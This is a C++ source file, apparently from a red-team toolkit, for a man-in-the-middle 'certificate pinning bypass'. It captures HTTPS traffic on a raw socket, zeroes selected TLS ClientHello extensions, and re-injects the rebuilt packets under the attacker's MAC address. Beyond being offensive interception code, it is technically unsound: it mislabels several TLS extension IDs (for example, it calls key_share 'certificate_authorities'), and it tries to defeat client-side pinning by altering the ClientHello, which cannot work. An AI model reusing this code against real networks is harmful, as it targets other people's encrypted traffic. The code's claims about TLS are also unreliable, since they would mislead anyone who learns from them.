#include "cert_pinning_bypass.h"
#include "utils.h"

#include <sys/socket.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <cstring>
#include <vector>
#include <openssl/ssl.h>
#include <openssl/err.h>

namespace redteam::mitm {

static SSL_CTX* g_ssl_ctx = nullptr;
static bool g_ssl_initialized = false;

void init_ssl_context() {
    if (g_ssl_initialized) return;
    SSL_library_init();
    SSL_load_error_strings();
    OpenSSL_add_all_algorithms();

    g_ssl_ctx = SSL_CTX_new(TLS_client_method());
    if (!g_ssl_ctx) return;

    SSL_CTX_set_verify(g_ssl_ctx, SSL_VERIFY_NONE, nullptr);
    SSL_CTX_set_options(g_ssl_ctx, SSL_OP_NO_SSLv2 | SSL_OP_NO_SSLv3 | SSL_OP_NO_TLSv1 | SSL_OP_NO_TLSv1_1);
    SSL_CTX_set_cipher_list(g_ssl_ctx, "HIGH:!aNULL:!kRSA:!PSK:!SRP:!MD5:!RC4");

    g_ssl_initialized = true;
}

void cleanup_ssl_context() {
    if (g_ssl_ctx) {
        SSL_CTX_free(g_ssl_ctx);
        g_ssl_ctx = nullptr;
    }
    g_ssl_initialized = false;
}

void cert_pinning_bypass_loop(const MitmConfig& config, const std::atomic<bool>& stopped) {
    init_ssl_context();
    if (!g_ssl_ctx) return;

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 0) return;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, config.interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_protocol = htons(ETH_P_ALL);

    uint8_t buffer[65536];

    while (!stopped.load()) {
        fd_set read_fds;
        FD_ZERO(&read_fds);
        FD_SET(sock, &read_fds);

        timeval tv;
        tv.tv_sec = 1;
        tv.tv_usec = 0;

        int sel = select(sock + 1, &read_fds, nullptr, nullptr, &tv);
        if (sel <= 0) continue;

        ssize_t recv_len = recvfrom(sock, buffer, sizeof(buffer), 0, nullptr, nullptr);
        if (recv_len < static_cast<ssize_t>(sizeof(struct ether_header) + sizeof(struct iphdr) + sizeof(struct tcphdr))) continue;

        struct ether_header* eth = reinterpret_cast<struct ether_header*>(buffer);
        if (ntohs(eth->ether_type) != ETH_P_IP) continue;

        struct iphdr* ip = reinterpret_cast<struct iphdr*>(buffer + sizeof(struct ether_header));
        if (ip->protocol != IPPROTO_TCP) continue;

        struct tcphdr* tcp = reinterpret_cast<struct tcphdr*>(reinterpret_cast<uint8_t*>(ip) + ip->ihl * 4);
        uint16_t dst_port = ntohs(tcp->dest);

        if (dst_port != 443 && dst_port != 8443 && dst_port != 9443) continue;

        uint8_t* payload = reinterpret_cast<uint8_t*>(tcp) + tcp->doff * 4;
        size_t payload_len = ntohs(ip->tot_len) - (ip->ihl * 4) - (tcp->doff * 4);
        if (payload_len < 5) continue;

        // Check for TLS ClientHello
        if (payload[0] == 0x16 && payload[1] == 0x03) {
            // Intercept and modify TLS handshake to bypass pinning
            std::vector<uint8_t> modified_payload = bypass_cert_pinning(payload, payload_len);
            if (modified_payload.size() != payload_len) {
                // Rebuild packet
                size_t new_ip_len = ip->ihl * 4 + tcp->doff * 4 + modified_payload.size();
                std::vector<uint8_t> new_packet(sizeof(struct ether_header) + new_ip_len);

                struct ether_header* new_eth = reinterpret_cast<struct ether_header*>(new_packet.data());
                memcpy(new_eth->ether_dhost, eth->ether_dhost, 6);
                memcpy(new_eth->ether_shost, attacker_mac, 6);
                new_eth->ether_type = htons(ETH_P_IP);

                struct iphdr* new_ip = reinterpret_cast<struct iphdr*>(new_packet.data() + sizeof(struct ether_header));
                memcpy(new_ip, ip, ip->ihl * 4);
                new_ip->tot_len = htons(new_ip_len);
                new_ip->check = 0;
                new_ip->check = checksum(reinterpret_cast<uint16_t*>(new_ip), ip->ihl * 4);

                struct tcphdr* new_tcp = reinterpret_cast<struct tcphdr*>(reinterpret_cast<uint8_t*>(new_ip) + ip->ihl * 4);
                memcpy(new_tcp, tcp, tcp->doff * 4);
                new_tcp->check = 0;

                memcpy(reinterpret_cast<uint8_t*>(new_tcp) + tcp->doff * 4, modified_payload.data(), modified_payload.size());

                struct pseudo_header {
                    uint32_t src;
                    uint32_t dst;
                    uint8_t zero;
                    uint8_t proto;
                    uint16_t len;
                } psh;
                psh.src = new_ip->saddr;
                psh.dst = new_ip->daddr;
                psh.zero = 0;
                psh.proto = IPPROTO_TCP;
                psh.len = htons(tcp->doff * 4 + modified_payload.size());

                uint32_t sum = 0;
                uint16_t* ptr = reinterpret_cast<uint16_t*>(&psh);
                for (int i = 0; i < sizeof(psh) / 2; ++i) sum += ptr[i];
                ptr = reinterpret_cast<uint16_t*>(new_tcp);
                for (size_t i = 0; i < (tcp->doff * 4 + modified_payload.size()) / 2; ++i) sum += ptr[i];
                if ((tcp->doff * 4 + modified_payload.size()) % 2) sum += *reinterpret_cast<uint8_t*>(ptr + (tcp->doff * 4 + modified_payload.size()) / 2);
                sum = (sum >> 16) + (sum & 0xFFFF);
                sum += (sum >> 16);
                new_tcp->check = ~sum;

                sendto(sock, new_packet.data(), new_packet.size(), 0,
                       reinterpret_cast<const struct sockaddr*>(&addr), sizeof(addr));
            }
        }
    }

    cleanup_ssl_context();
    close(sock);
}

std::vector<uint8_t> bypass_cert_pinning(const uint8_t* payload, size_t len) {
    std::vector<uint8_t> result(payload, payload + len);

    // Look for TLS extensions that indicate certificate pinning
    // This is a simplified bypass - real implementation would be more complex
    if (len < 50) return result;

    // Find ClientHello message
    size_t pos = 0;
    while (pos + 4 < len) {
        uint8_t content_type = result[pos];
        uint16_t version = ntohs(*reinterpret_cast<const uint16_t*>(result.data() + pos + 1));
        uint16_t record_len = ntohs(*reinterpret_cast<const uint16_t*>(result.data() + pos + 3));

        if (content_type == 0x16 && pos + 5 + record_len <= len) {
            // Handshake message
            uint8_t handshake_type = result[pos + 5];
            uint32_t handshake_len = (result[pos + 6] << 16) | (result[pos + 7] << 8) | result[pos + 8];

            if (handshake_type == 0x01) { // ClientHello
                size_t hello_start = pos + 9;
                if (hello_start + 38 > len) break;

                // Skip client version, random, session ID
                size_t ptr = hello_start + 2 + 32;
                if (ptr + 1 > len) break;
                uint8_t session_id_len = result[ptr];
                ptr += 1 + session_id_len;

                if (ptr + 2 > len) break;
                uint16_t cipher_suites_len = ntohs(*reinterpret_cast<uint16_t*>(result.data() + ptr));
                ptr += 2 + cipher_suites_len;

                if (ptr + 1 > len) break;
                uint8_t compression_methods_len = result[ptr];
                ptr += 1 + compression_methods_len;

                if (ptr + 2 > len) break;
                uint16_t extensions_len = ntohs(*reinterpret_cast<uint16_t*>(result.data() + ptr));
                ptr += 2;

                size_t extensions_end = ptr + extensions_len;
                while (ptr + 4 <= extensions_end && ptr < len) {
                    uint16_t ext_type = ntohs(*reinterpret_cast<uint16_t*>(result.data() + ptr));
                    uint16_t ext_len = ntohs(*reinterpret_cast<uint16_t*>(result.data() + ptr + 2));

                    // Remove or modify pinning-related extensions
                    if (ext_type == 0x000D || // signature_algorithms
                        ext_type == 0x0011 || // extended_master_secret
                        ext_type == 0x002D || // compress_certificate
                        ext_type == 0x0033) { // certificate_authorities
                        // Zero out this extension to weaken pinning
                        if (ptr + 4 + ext_len <= result.size()) {
                            memset(result.data() + ptr, 0, 4 + ext_len);
                        }
                    }

                    ptr += 4 + ext_len;
                }
            }
        }

        pos += 5 + record_len;
    }

    return result;
}

} // namespace redteam::mitm